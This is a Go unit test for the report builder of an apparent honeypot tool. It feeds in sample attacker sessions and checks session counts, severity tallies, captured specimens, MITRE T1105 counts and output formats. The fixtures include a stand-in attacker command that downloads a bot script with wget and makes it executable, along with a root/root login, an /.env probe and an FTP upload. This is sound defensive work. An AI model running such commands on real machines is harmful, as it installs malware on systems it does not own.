package report

import (
	"bytes"
	"strings"
	"testing"
	"time"

	"github.com/betulaydurmuss/lurelab/internal/classify"
	"github.com/betulaydurmuss/lurelab/internal/session"
)

var t0 = time.Date(2026, 12, 7, 3, 0, 0, 0, time.UTC)

func rec(id, src, svc string, at time.Time, evs ...session.Event) session.Record {
	r := session.Record{ID: id, Source: src, Service: svc, Start: at, End: at.Add(time.Minute), Events: evs}
	r.Verdict = classify.Classify(r)
	return r
}

func sample() []session.Record {
	return []session.Record{
		rec("a", "203.0.113.7", "telnet", t0,
			session.Event{Kind: session.Login, User: "root", Pass: "root", OK: true},
			session.Event{Kind: session.Command, Text: "cd /tmp; wget http://198.51.100.9/bot.sh; chmod +x bot.sh"}),
		rec("b", "203.0.113.7", "http", t0.Add(time.Hour),
			session.Event{Kind: session.Request, Method: "GET", Path: "/.env", Agent: "zgrab/0.x"}),
		rec("c", "192.0.2.44", "ftp", t0.Add(2*time.Hour),
			session.Event{Kind: session.Login, User: "anonymous", Pass: "a@b", OK: true},
			session.Event{Kind: session.Upload, Text: "STOR x.sh"}),
	}
}

func TestBuild(t *testing.T) {
	s := Build(sample(), 1)
	if s.Sessions != 3 || s.Live != 1 || s.Sources != 2 || s.Logins != 2 || s.Commands != 1 || s.Requests != 1 {
		t.Fatalf("%+v", s)
	}
	if s.BySeverity["high"] != 2 || s.Hours[3] != 1 {
		t.Fatalf("severity %v hours %v", s.BySeverity, s.Hours)
	}
	if s.TopSources[0].Addr != "203.0.113.7" || s.TopSources[0].Sessions != 2 || s.TopSources[0].Worst != "high" {
		t.Fatalf("sources %+v", s.TopSources)
	}
	if len(s.Specimens) != 2 || s.Specimens[0].Kind != "upload" || s.Specimens[1].What != "http://198.51.100.9/bot.sh" {
		t.Fatalf("specimens %+v", s.Specimens)
	}
	if len(s.Catches) != 3 || s.Catches[0].ID != "c" {
		t.Fatalf("catches %+v", s.Catches)
	}
	var t1105 int
	for _, h := range s.Techniques {
		if h.ID == "T1105" {
			t1105 = h.Count
		}
	}
	if t1105 != 2 {
		t.Fatalf("T1105 count %d", t1105)
	}
}

func TestRender(t *testing.T) {
	s := Build(sample(), 0)
	for _, f := range Formats {
		var buf bytes.Buffer
		if err := Render(&buf, f, s); err != nil {
			t.Fatal(err)
		}
		if !strings.Contains(buf.String(), "198.51.100.9") {
			t.Errorf("%s output lacks the specimen:\n%s", f, buf.String())
		}
	}
	if Render(&bytes.Buffer{}, "xml", s) == nil {
		t.Fatal("unknown format accepted")
	}
}
